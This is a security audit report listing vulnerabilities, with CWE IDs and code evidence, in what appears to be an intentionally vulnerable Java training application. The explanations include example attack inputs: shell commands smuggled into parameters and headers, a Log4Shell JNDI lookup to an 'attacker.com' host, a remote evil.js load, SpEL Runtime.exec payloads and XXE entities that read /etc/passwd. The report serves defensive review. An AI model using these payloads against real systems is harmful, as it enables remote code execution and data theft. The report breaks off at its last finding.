
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Java RMI endpoint deserializes untrusted data without a deserialization filter
- **File**: `src/main/java/org/joychou/RMI/Server.java:19-22`
- **CWE**: CWE-502
- **Evidence**:
```java
Hello stub = (Hello) UnicastRemoteObject.exportObject(obj, 0);
LocateRegistry.createRegistry(1099);
Registry registry = LocateRegistry.getRegistry();
registry.bind("Hello", stub);
```
- **Explanation**: The application exposes a Java RMI service on port 1099 (binding the `Hello` remote object) with no `java.rmi.server.RMIClientSocketFactory`/`RMIServerSocketFactory` restrictions and, more importantly, no `ObjectInputFilter` (`sun.rmi.registry.registryFilter` / `ObjectInputFilter` set via `UnicastRemoteObject.exportObject` or system properties). RMI endpoints deserialize arbitrary Java objects from the network stream. Any attacker with network access to port 1099 can send crafted serialized objects (e.g., ysoserial gadget chains present on the classpath) to the RMI registry/endpoint, achieving remote code execution. The service also binds on all interfaces with no authentication, exposing the deserialization attack surface to any reachable client.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via `filepath` parameter
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```
String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
```
- **Explanation**: User-controlled `filepath` is concatenated into a `sh -c` command. Requesting `/codeinject?filepath=/tmp;cat /etc/passwd` executes arbitrary commands on the server with the application's privileges.

### [CRITICAL] OS Command Injection via Host header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```
String host = request.getHeader("host");
...
String[] cmdList = new String[]{"sh", "-c", "curl " + host};
```
- **Explanation**: The attacker-supplied `Host` header is concatenated into a `sh -c` command. Sending `Host: hacked by joychou;cat /etc/passwd` (or backtick/`$()` payloads) to `/codeinject/host` yields arbitrary command execution; output is returned in the HTTP response.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] Reflected-origin CORS misconfiguration allowing credential theft
- **File**: `src/main/java/org/joychou/controller/Cors.java:26-30`
- **CWE**: CWE-942
- **Evidence**:
```java
String origin = request.getHeader("origin");
response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The `Access-Control-Allow-Origin` header is set to the attacker-supplied `Origin` header verbatim, combined with `Access-Control-Allow-Credentials: true`. Any origin is therefore allowed cross-origin access with cookies, so a malicious site can read the authenticated victim's sensitive data (`info`, containing name and phone number) via JavaScript.

### [HIGH] Insecure CORS check bypassed by trusting reflected Origin on empty-origin requests
- **File**: `src/main/java/org/joychou/controller/Cors.java:104-116`
- **CWE**: CWE-942
- **Evidence**:
```java
if (origin != null && SecurityUtil.checkURL(origin) == null) {
    return "Origin is not safe.";
}
response.setHeader("Access-Control-Allow-Origin", origin);
response.setHeader("Access-Control-Allow-Credentials", "true");
```
- **Explanation**: The whitelist check is skipped entirely when the `Origin` header is absent. The response then reflects `Access-Control-Allow-Origin: null` (since `origin` is null) with `Access-Control-Allow-Credentials: true`. An attacker can trigger requests with a `null` origin (e.g., from a sandboxed iframe `srcdoc` or `document.domain` tricks / `Origin: null` header sent by crafted fetch), and if the endpoint relies on this origin check for protection (it returns user info via `LoginUtils.getUserInfo2JsonStr`), the whitelist can be bypassed to read authenticated data cross-origin with credentials. Additionally, depending on `SecurityUtil.checkURL`, origins like `http://joychou.org.evil.com` may pass if suffix matching is used, though the code for it isn't shown.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Unsafe Java deserialization of attacker-controlled cookie (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:48-50`
- **CWE**: CWE-502
- **Evidence**:
```
String rememberMe = cookie.getValue();
byte[] decoded = Base64.getDecoder().decode(rememberMe);

ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
ObjectInputStream in = new ObjectInputStream(bytes);
in.readObject();
```
- **Explanation**: The raw `rememberMe` cookie is base64-decoded and passed directly to a standard `ObjectInputStream.readObject()` with no class allow-list. An attacker supplies a ysoserial gadget payload (e.g. CommonsCollections, per the comment on line 33) as the cookie value and achieves unauthenticated remote code execution on the server.

### [CRITICAL] Jackson polymorphic deserialization with default typing enabled (RCE)
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:89-94`
- **CWE**: CWE-502
- **Evidence**:
```
public void Jackson(String payload) {
    ObjectMapper mapper = new ObjectMapper();
    mapper.enableDefaultTyping();
    try {
        Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The attacker-supplied `payload` request parameter is deserialized with `enableDefaultTyping()` on an `Object` target. This allows `["class.name", {...}]` polymorphic typing to instantiate arbitrary classes from the classpath (e.g. `JndiRealmFactory` / `JdbcRowSetImpl` triggering JNDI lookup to LDAP/RMI servers), leading to unauthenticated RCE via JNDI injection, as hinted by the commented payload on line 87.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Fastjson Deserialization of Untrusted Input (RCE)
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: User-supplied POST body is parsed directly by Fastjson with default autotype handling (depending on Fastjson version, `parseObject` processes `@type` and instantiates arbitrary classes). An attacker submits a crafted JSON payload with `@type` (e.g., `TemplatesImpl`/`JdbcRowSetImpl` gadget chains) to achieve remote code execution on the server. The hardcoded exploit payload at lines 32–33 demonstrates exactly this attack chain works against the library in use. Impact: unauthenticated full server compromise.

## src/main/java/org/joychou/controller/FileUpload.java

### [HIGH] Path traversal in file upload via attacker-controlled filename
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62` (and `:144`)
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: `getOriginalFilename()` is fully controlled by the client (multipart `filename` header) and is concatenated directly to the upload directory without normalization. A filename like `../../etc/cron.d/pwn` or `..\..\webapps\app\shell.jsp` lets an attacker write arbitrary files outside `/tmp/`, e.g. overwriting web application files, cron jobs, or dropping a web shell into a served directory — leading to remote code execution. The same flaw exists in `uploadPicture` (line 144), where all three checks (suffix whitelist, MIME blacklist, image content) operate on the original filename/content but the final write still traverses: e.g. filename `x.jpg/../../../etc/passwd` passes the suffix check (ends in `.jpg`) yet writes elsewhere.

### [MEDIUM] Race condition on static state enables deletion of arbitrary path in shared field
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:36`
- **CWE**: CWE-362
- **Evidence**:
```java
private static String randomFilePath = "";
...
randomFilePath = UPLOADED_FOLDER + uuid + suffix;
...
deleteFile(randomFilePath);
```
- **Explanation**: `randomFilePath` is a non-thread-safe static field set in `convert()` and later passed to `deleteFile()`. With concurrent uploads, one request can set `randomFilePath` to a new path between another request's `convert()` and `deleteFile()` calls, causing `deleteFile` to remove another user's temp file (or, if paths overlap, files at attacker-influenced locations). This can also break the picture-validation flow itself, undermining the "is image" check for concurrent requests.

### [LOW] Denial-of-service / crash via missing filename and exception handling
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:89-90`
- **CWE**: CWE-476
- **Evidence**:
```java
String fileName = multifile.getOriginalFilename();
String Suffix = fileName.substring(fileName.lastIndexOf("."));
```
- **Explanation**: If no filename is supplied, `getOriginalFilename()` may return `null` (NPE) or a name without a dot (in which case `lastIndexOf(".")` returns `-1` and `substring` throws `StringIndexOutOfBoundsException`). The exception propagates out of the controller, causing a 500 error and skipping cleanup, leaving attacker-written temp files (created by `convert()`) on disk.

## src/main/java/org/joychou/controller/Jwt.java

### [LOW] JWT session cookie set without HttpOnly flag
- **File**: `src/main/java/org/joychou/controller/Jwt.java:40-44`
- **CWE**: CWE-1004 (Sensitive Cookie Information Without 'HttpOnly' Flag)
- **Evidence**:
```java
Cookie cookie = new Cookie(COOKIE_NAME, token);

cookie.setMaxAge(86400);    // 1 DAY
cookie.setPath("/");
cookie.setSecure(true);
response.addCookie(cookie);
```
- **Explanation**: The JWT token cookie is set with `Secure` but never with `HttpOnly`. Any XSS in the application can read `document.cookie` and steal the JWT, allowing full session hijacking until token expiry (1 day). Use `cookie.setHttpOnly(true)`.

Note: whether the JWT signature is actually verified on the `/jwt/getName` path depends on `JwtUtils.getNicknameByJavaJwt`, which is not shown; no signature-verification flaw can be confirmed from this file alone.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell – JNDI injection via user input passed to Log4j
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```
@RequestMapping(value = "/log4j")
public String log4j(String token) {
    logger.error(token);
    return token;
}
```
- **Explanation**: The attacker-controlled `token` request parameter is passed directly to the Log4j 2 logger. On a vulnerable Log4j version (< 2.15, before Log4Shell mitigations), the message is evaluated for `${...}` lookups, so a request like `/log4j?token=${jndi:ldap://attacker.com/x}` triggers a JNDI lookup causing remote code execution via a malicious LDAP/RMI server. The code comment itself acknowledges the vulnerability and that the fix is updating Log4j, confirming the dependency is vulnerable.

## src/main/java/org/joychou/controller/PathTraversal.java

### [HIGH] Path Traversal in `/path_traversal/vul` endpoint
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:24-27`
- **CWE**: CWE-22
- **Evidence**:
```
@GetMapping("/path_traversal/vul")
public String getImage(String filepath) throws IOException {
    return getImgBase64(filepath);
}
...
File f = new File(imgFile);
if (f.exists() && !f.isDirectory()) {
    byte[] data = Files.readAllBytes(Paths.get(imgFile));
```
- **Explanation**: The user-supplied `filepath` parameter is passed directly to file reading without any validation or canonicalization. An attacker can supply `../../../../../etc/passwd` (or an absolute path like `/etc/passwd`) to read arbitrary files on the server. The file contents are returned Base64-encoded in the HTTP response, enabling unauthenticated disclosure of sensitive files (configuration, credentials, source code). The secured endpoint at line 29 shows a filter exists but is not applied here.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via QLExpress expression injection
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:22-26`
- **CWE**: CWE-95 (Eval Injection)
- **Evidence**:
```java
String express = WebUtils.getRequestBody(req);
ExpressRunner runner = new ExpressRunner();
DefaultContext<String, Object> context = new DefaultContext<String, Object>();
Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/qlexpress/vuln1` endpoint takes the raw HTTP request body and executes it directly as a QLExpress script with no sanitization or sandbox restrictions (`setForbidInvokeSecurityRiskMethods` is not enabled). QLExpress allows full Java API access from expressions, so an attacker can achieve unauthenticated remote code execution, e.g. the URLClassLoader payload shown in the code's own comment — loading a remote class and instantiating it runs its static/constructor code — or directly invoking `Runtime.getRuntime().exec("...")`. Since the result is returned in the response, the endpoint also works as a read/write oracle for arbitrary expression output.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
public String CommandExec(String cmd) {
    ...
    Process p = run.exec(cmd);
```
- **Explanation**: The `cmd` request parameter is passed directly to `Runtime.exec`, executing arbitrary OS commands with the application's privileges. An attacker sends `GET /rce/runtime/exec?cmd=id` and gets command output in the response.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
String[] arrCmd = {"/bin/sh", "-c", cmd};
ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
```
- **Explanation**: User-controlled `cmd` is executed through `/bin/sh -c`, allowing arbitrary shell command execution, e.g. `/rce/ProcessBuilder?cmd=cat%20/etc/passwd`.

### [CRITICAL] Remote Code Execution via ScriptEngine load of attacker URL
- **File**: `src/main/java/org/joychou/controller/Rce.java:99-100`
- **CWE**: CWE-94
- **Evidence**:
```java
String cmd = String.format("load(\"%s\")", jsurl);
engine.eval(cmd, bindings);
```
- **Explanation**: The attacker-supplied `jsurl` is loaded and evaluated by the Nashorn JS engine. Hosting a JS file that calls `java.lang.Runtime.getRuntime().exec(...)` yields full RCE via `GET /rce/jscmd?jsurl=http://attacker/evil.js`.

### [CRITICAL] Insecure Deserialization via SnakeYAML (unsafe Yaml constructor)
- **File**: `src/main/java/org/joychou/controller/Rce.java:112-113`
- **CWE**: CWE-502
- **Evidence**:
```java
Yaml y = new Yaml();
y.load(content);
```
- **Explanation**: Default SnakeYAML allows arbitrary Java object instantiation via `!!` tags (e.g., `!!javax.script.ScriptEngineManager` with a `URLClassLoader` loading a remote jar), leading to unauthenticated RCE through `/rce/vuln/yarm?content=...`.

### [CRITICAL] Remote Code Execution via GroovyShell evaluation
- **File`: `src/main/java/org/joychou/controller/Rce.java:128-129`
- **CWE**: CWE-94
- **Evidence**:
```java
GroovyShell groovyShell = new GroovyShell();
groovyShell.evaluate(content);
```
- **Explanation**: The `content` parameter is evaluated as Groovy code, allowing arbitrary code execution, e.g. `GET /rce/groovy?content="id".execute().text`.

## src/main/java/org/joychou/controller/SQLI.java

### [HIGH] SQL Injection via string concatenation in JDBC query
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
...
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The attacker-controlled `username` parameter is concatenated directly into the SQL query executed via a `Statement`. An attacker can inject e.g. `' OR '1'='1` to bypass the WHERE clause, or use UNION/stacked payload to exfiltrate arbitrary table data (passwords are returned in the response), or extract data via error-based/time-based inference.

### [HIGH] SQL Injection despite PreparedStatement (query built by concatenation)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: The parameter is concatenated into the SQL string before `prepareStatement`, so no parameterization occurs. Same exploitation as above: `' OR '1'='1` returns all users including password hashes; UNION-based payloads can read arbitrary tables.

### [HIGH] MyBatis SQL injection via `${}` in mapper (vuln01)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The mapper `findByUserNameVuln01` interpolates the raw user input into the SQL (per the comment: `where username = 'joychou' or '1'='1'`), i.e. a `${}` binding. An attacker can inject `' or '1'='1` or UNION payloads to dump the users table (including passwords) or other tables.

### [HIGH] MyBatis SQL injection via `${}` in mapper (vuln02)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: Same `${}` interpolation inside a LIKE clause (comment shows `'%joychou' or '1'='1%'`). Injected boolean conditions return all rows; UNION-based injection allows arbitrary data extraction.

### [HIGH] ORDER BY SQL injection in MyBatis mapper (vuln03)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is interpolated into the ORDER BY clause (comment: `order by id desc--`). Since ORDER BY cannot be parameterized, an attacker can use `IF()`/CASE-based time-based or boolean-based blind injection to exfiltrate the entire database contents.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] SSRF via user-controlled URL with no validation
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45-47`
- **CWE**: CWE-918
- **Evidence**:
```
@RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
public String URLConnectionVuln(String url) {
    return HttpUtils.URLConnection(url);
}
```
- **Explanation**: The `url` request parameter is passed directly to an HTTP request with no scheme or host validation. An attacker can request `file:///etc/passwd` (URLConnection supports file/ftp/http/jar protocols), internal HTTP services (e.g., `http://127.0.0.1:6379`, cloud metadata `http://169.254.169.254/`), and follows redirects by default, allowing bypass into internal networks. The response body is returned to the attacker, enabling full reading of internal resources.

### [CRITICAL] SSRF via user-controlled URL (HttpURLConnection)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:87-90`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpURLConnection/vuln")
public String httpURLConnectionVuln(@RequestParam String url) {
    return HttpUtils.HttpURLConnection(url);
}
```
- **Explanation**: Same unvalidated URL fetch as above; follows redirects by default and returns the response, allowing access to internal services and file protocol via `URL` handlers.

### [CRITICAL] SSRF via openStream endpoint (arbitrary protocols, no validation)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:118-146`
- **CWE**: CWE-918
- **Evidence**:
```
URL u = new URL(url);
...
inputStream = u.openStream(); // send request
outputStream = response.getOutputStream();
while ((length = inputStream.read(bytes)) > 0) {
    outputStream.write(bytes, 0, length);
}
```
- **Explanation**: The URL is fetched with `openStream()` with no scheme or host check, so `file:///etc/passwd` reads local files (streamed back in the HTTP response) and internal HTTP endpoints can be probed/read. Follows redirects by default, defeating any allowlist on the first hop.

### [HIGH] SSRF via user-controlled URL (HttpAsyncClient)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:265-268`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/HttpSyncClients/vuln")
public String HttpSyncClients(@RequestParam("url") String url) {
    return HttpUtils.HttpAsyncClients(url);
}
```
- **Explanation**: Unvalidated URL fetch; attacker can target internal network services and read responses, enabling pivoting from the application server.

### [HIGH] SSRF via user-controlled URL (RestTemplate with redirects followed)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:285-290`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/restTemplate/vuln2")
public String RestTemplateUrl(String url){
    HttpHeaders headers = new HttpHeaders();
    headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
    return httpService.RequestHttp(url, headers);
}
```
- **Explanation**: `RequestHttp` follows redirects by default, so even if scheme checks existed elsewhere, an attacker could redirect from an allowed host to an internal target. Unvalidated URL allows direct access to internal services with the response returned.

### [HIGH] SSRF via user-controlled URL (Hutool HttpUtil.get)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:298-301`
- **CWE**: CWE-918
- **Evidence**:
```
@GetMapping("/hutool/vuln")
public String hutoolHttp(String url){
    return HttpUtil.get(url);
}
```
- **Explanation**: The URL parameter is fetched with no validation; attacker can scan and read internal services (including cloud metadata endpoints) and receive the response body.

### [HIGH] SSRF protection vulnerable to DNS rebinding (TOCTOU)
- **File**: `src/main/java/org/joychou/controller/SSRF.java:308-315`
- **CWE**: CWE-918
- **Evidence**:
```
java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
    return "Dangerous url";
}
return HttpUtil.get(url);
```
- **Explanation**: The URL host is resolved and validated in `checkSSRFWithoutRedirect`, then resolved *again* by `HttpUtil.get` — a classic TOCTOU DNS rebinding gap. Setting the DNS cache TTL to 0 (the endpoint even explicitly disables caching) makes rebinding trivial: first resolution returns a public IP to pass the check, second resolution returns `127.0.0.1` or an internal IP, granting the attacker access to internal services with the response returned.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (RCE) via Velocity.evaluate
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```
@GetMapping("/velocity")
public void velocity(String template) {
    ...
    Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The unauthenticated HTTP GET parameter `template` is passed directly as a Velocity template to `Velocity.evaluate`. An attacker can inject Velocity directives/expressions (e.g. `#set($e="e");$e.getClass().forName("java.lang.Runtime")...`) to invoke arbitrary classes and achieve remote code execution on the server, as demonstrated in the code's own comment.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Expression Injection via user-controlled input
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Expression Language Injection)
- **Evidence**:
```
public String spel_vuln1(String value) {
    ExpressionParser parser = new SpelExpressionParser();
    return parser.parseExpression(value).getValue().toString();
}
```
- **Explanation**: The raw HTTP parameter `value` is parsed and evaluated as a SpEL expression with the default `StandardEvaluationContext`, which allows type references and method invocation. An attacker can send e.g. `T(java.lang.Runtime).getRuntime().exec("...")` (or use `ProcessBuilder`) to achieve unauthenticated remote code execution on the server.

### [CRITICAL] SpEL Expression Injection via template evaluation with StandardEvaluationContext
- **File**: `src/main/java/org/joychou/controller/SpEL.java:39-40`
- **CWE**: CWE-917
- **Evidence**:
```
StandardEvaluationContext context = new StandardEvaluationContext();
SpelExpressionParser parser = new SpelExpressionParser();
Expression expression = parser.parseExpression(value, new TemplateParserContext());
Object x = expression.getValue(context);
```
- **Explanation**: Although a `TemplateParserContext` is used, the user-supplied `value` is evaluated inside a `StandardEvaluationContext`. An attacker wraps arbitrary code in the template delimiters, e.g. `#{T(java.lang.Runtime).getRuntime().exec('calc')}`, resulting in unauthenticated remote code execution. The `/spel/sec` endpoint shows the correct fix: `SimpleEvaluationContext.forReadOnlyDataBinding()`, which blocks type references and constructor/method invocation on arbitrary types.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect in `/urlRedirect/redirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:32-34`
- **CWE**: CWE-601
- **Evidence**:
```java
public String redirect(@RequestParam("url") String url) {
    return "redirect:" + url;
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly into a Spring redirect view with no validation or whitelist. An attacker can craft `http://host/urlRedirect/redirect?url=https://evil.example.com` (or a scheme-relative `//evil.com`) that redirects victims to a phishing/malware site, weaponizing the trusted domain.

### [HIGH] Open Redirect via Attacker-Controlled `Location` Header in `/urlRedirect/setHeader`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:42-46`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
response.setHeader("Location", url);
```
- **Explanation**: The raw `url` parameter is placed directly into the `Location` header of a 301 response with no validation. Attackers can redirect users to arbitrary external sites (phishing, OAuth token theft via redirect_uri flows). Browsers block header injection via CR/LF in modern servlet containers, but the open redirect itself is fully exploitable.

### [HIGH] Open Redirect in `/urlRedirect/sendRedirect`
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:54-57`
- **CWE**: CWE-601
- **Evidence**:
```java
String url = request.getParameter("url");
response.sendRedirect(url); // 302 redirect
```
- **Explanation**: `sendRedirect` is called with the unvalidated user-controlled `url` parameter. A request such as `/urlRedirect/sendRedirect?url=https://evil.example.com` issues a 302 to any attacker-chosen URL. Note the contrast with the secure endpoint `/sendRedirect/sec` in the same file, which validates via `SecurityUtil.checkURL(url)` — this endpoint lacks that check.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected XSS via unescaped request parameter
- **File**: `src/main/java/org/joychou/controller/XSS.java:29-31`
- **CWE**: CWE-79
- **Evidence**:
```
@RequestMapping("/reflect")
@ResponseBody
public static String reflect(String xss) {
    return xss;
}
```
- **Explanation**: The user-supplied `xss` parameter is returned directly in the HTTP response body without HTML encoding. An attacker can craft a URL like `/xss/reflect?xss=<script>alert(1)</script>` and send it to a victim; the injected JavaScript executes in the victim's browser session, enabling cookie theft, session hijacking, or defacement. (Spring's `@ResponseBody` String return with default text/html content type does not sanitize output.)

### [HIGH] Stored XSS via cookie value reflected without encoding
- **File**: `src/main/java/org/joychou/controller/XSS.java:42-46, 57-59`
- **CWE**: CWE-79
- **Evidence**:
```
Cookie cookie = new Cookie("xss", xss);
response.addCookie(cookie);
...
public String show(@CookieValue("xss") String xss) {
    return xss;
}
```
- **Explanation**: The attacker-controlled `xss` parameter is stored in a cookie (Step 1) and later echoed verbatim into the response body by `/xss/stored/show` (Step 2). Because the cookie is set on the victim's browser, an attacker can lure a victim to the store endpoint with a malicious payload; every subsequent request to `/stored/show` executes the payload, resulting in persistent/stored XSS in the victim's session.

## src/main/java/org/joychou/controller/XStreamRce.java

### [CRITICAL] Insecure XStream deserialization (RCE)
- **File**: `src/main/java/org/joychou/controller/XStreamRce.java`:27-29
- **CWE**: CWE-502
- **Evidence**:
```java
XStream xstream = new XStream(new DomDriver());
xstream.addPermission(AnyTypePermission.ANY); // This will cause all XStream versions to be affected.
xstream.fromXML(xml);
```
- **Explanation**: The endpoint deserializes attacker-controlled XML from the request body with `AnyTypePermission.ANY`, allowing arbitrary type instantiation. An attacker posts a crafted XML payload (e.g., using known gadget chains such as `EventHandler`/`ProcessBuilder` or `javax.naming` JNDI gadgets depending on the classpath) to trigger remote code execution on the server. The wildcard permission bypasses XStream's security framework, affecting even patched versions (≥1.4.11). Impact: full server compromise. Fix: remove `AnyTypePermission.ANY` and use explicit type permissions (`allowTypes`/`allowTypesByWildcard`) restricted to expected DTOs.

## src/main/java/org/joychou/controller/XXE.java

### [HIGH] XXE in XMLReader (default parser, external entities enabled)
- **File**: `src/main/java/org/joychou/controller/XXE.java:53-54`
- **CWE**: CWE-611
- **Evidence**:
```
XMLReader xmlReader = XMLReaderFactory.createXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));  // parse xml
```
- **Explanation**: The default `XMLReader` resolves external entities. An attacker POSTs XML containing a DTD with an external entity (e.g. `<!ENTITY xxe SYSTEM "file:///etc/passwd">`), which the parser resolves. Since parsed node values are logged (and in other endpoints reflected), this allows local file disclosure, internal SSRF, or SMB-based NTLM hash capture. Exploitable endpoint: `POST /xxe/xmlReader/vuln`.

### [HIGH] XXE in JDOM SAXBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:92-94`
- **CWE**: CWE-611
- **Evidence**:
```
SAXBuilder builder = new SAXBuilder();
// org.jdom2.Document document
builder.build(new InputSource(new StringReader(body)));  // cause xxe
```
- **Explanation**: `SAXBuilder` with default configuration permits DTDs and external entities. Attacker-supplied XML with an external entity leads to arbitrary file read or internal network requests (SSRF) at `POST /xxe/SAXBuilder/vuln`.

### [HIGH] XXE in dom4j SAXReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:129-131`
- **CWE**: CWE-611
- **Evidence**:
```
SAXReader reader = new SAXReader();
// org.dom4j.Document document
reader.read(new InputSource(new StringReader(body))); // cause xxe
```
- **Explanation**: Default `SAXReader` allows external entity resolution. Attacker-supplied XML with an external entity results in arbitrary file disclosure or SSRF at `POST /xxe/SAXReader/vuln`.

### [HIGH] XXE in SAXParser
- **File**: `src/main/java/org/joychou/controller/XXE.java:166-168`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser parser = spf.newSAXParser();
parser.parse(new InputSource(new StringReader(body)), new DefaultHandler());  // parse xml
```
- **Explanation**: `SAXParserFactory` is not configured to disable DTDs or external entities. Attacker-supplied XML with an external entity is resolved, enabling file read / SSRF at `POST /xxe/SAXParser/vuln`.

### [HIGH] XXE in Apache Commons Digester
- **File**: `src/main/java/org/joychou/controller/XXE.java:204-205`
- **CWE**: CWE-611
- **Evidence**:
```
Digester digester = new Digester();
digester.parse(new StringReader(body));  // parse xml
```
- **Explanation**: `Digester` uses an internally created SAX parser with external entity resolution enabled. Attacker-supplied XML with an external entity is resolved, allowing file disclosure or SSRF at `POST /xxe/Digester/vuln`.

### [HIGH] XXE in DocumentBuilder with attacker-controlled InputStream
- **File**: `src/main/java/org/joychou/controller/XXE.java:239-242`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
DocumentBuilder db = dbf.newDocumentBuilder();
InputSource is = new InputSource(request.getInputStream());
Document document = db.parse(is);  // parse xml
```
- **Explanation**: `DocumentBuilderFactory` has no hardening, and the parsed node values are reflected back to the client (`buf.toString()` returned), making this a directly exploitable, non-blind XXE: an entity pointing at `file:///etc/passwd` returns the file contents in the HTTP response. Endpoint: `POST /xxe/DocumentBuilder/vuln`.

### [HIGH] XInclude-based file disclosure in DocumentBuilder
- **File**: `src/main/java/org/joychou/controller/XXE.java:292-298`
- **CWE**: CWE-611
- **Evidence**:
```
DocumentBuilderFactory dbf = DocumentBuilderFactory.newInstance();
dbf.setXIncludeAware(true);   // 支持XInclude
dbf.setNamespaceAware(true);  // 支持XInclude
DocumentBuilder db = dbf.newDocumentBuilder();
...
Document document = db.parse(is);  // parse xml
```
- **Explanation**: XInclude is explicitly enabled without any restrictions. An attacker submits XML with `<xi:include href="file:///etc/passwd" parse="text"/>` to `POST /xxe/DocumentBuilder/xinclude/vuln`, causing arbitrary local file content to be read (and via `response()` at least logged), enabling file disclosure and SSRF.

### [HIGH] XXE in SAXParser-derived XMLReader
- **File**: `src/main/java/org/joychou/controller/XXE.java:348-351`
- **CWE**: CWE-611
- **Evidence**:
```
SAXParserFactory spf = SAXParserFactory.newInstance();
SAXParser saxParser = spf.newSAXParser();
XMLReader xmlReader = saxParser.getXMLReader();
xmlReader.parse(new InputSource(new StringReader(body)));
```
- **Explanation**: The XMLReader obtained from an unhardened `SAXParserFactory` resolves external entities. Attacker-supplied XML with external entities leads to arbitrary file read or SSRF at `POST /xxe/XMLReader/vuln`.

### [HIGH] XXE in dom4j DocumentHelper.parseText
- **File**: `src/main/java/org/joychou/controller/XXE.java:391-392`
- **CWE**: CWE-611
- **Evidence**:
```
String body = WebUtils.getRequestBody(req);
DocumentHelper.parseText(body); // parse xml
```
- **Explanation**: `DocumentHelper.parseText` with a vulnerable dom4j version (< 2.1.1) resolves external entities from attacker-controlled XML, enabling arbitrary file read or internal network requests (SSRF) at `POST /xxe/DocumentHelper/vuln`.

### [HIGH] XXE via Spring Data Projection (XMLBeam) — CVE-2018-1259
- **File**: `src/main/java/org/joychou/controller/XXE.java:419-423`
- **CWE**: CWE-611
- **Evidence**:
